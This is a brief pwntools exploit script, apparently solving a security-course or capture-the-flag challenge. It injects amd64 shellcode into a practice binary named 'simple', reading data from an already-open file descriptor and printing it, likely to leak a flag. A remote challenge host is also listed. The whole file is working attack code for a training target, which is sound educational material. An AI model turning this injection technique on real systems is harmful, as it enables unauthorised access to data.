from pwn import *

host = "6447.lol"
port = "3003"
local = "./simple"

p = process(local)
# p = remote(host, port)
context.arch = "amd64"

payload = asm("""
							xor rax, rax
							mov rdi, 1000
							sub rsp, 100
							mov rsi, rsp
							mov rdx, 100
							syscall

							mov rdx, rax
							mov rdi, 1
							mov rsi, rsp
							mov rax, 1
							syscall

""")

p.sendlineafter(b"shellcode:", payload)

p.interactive()
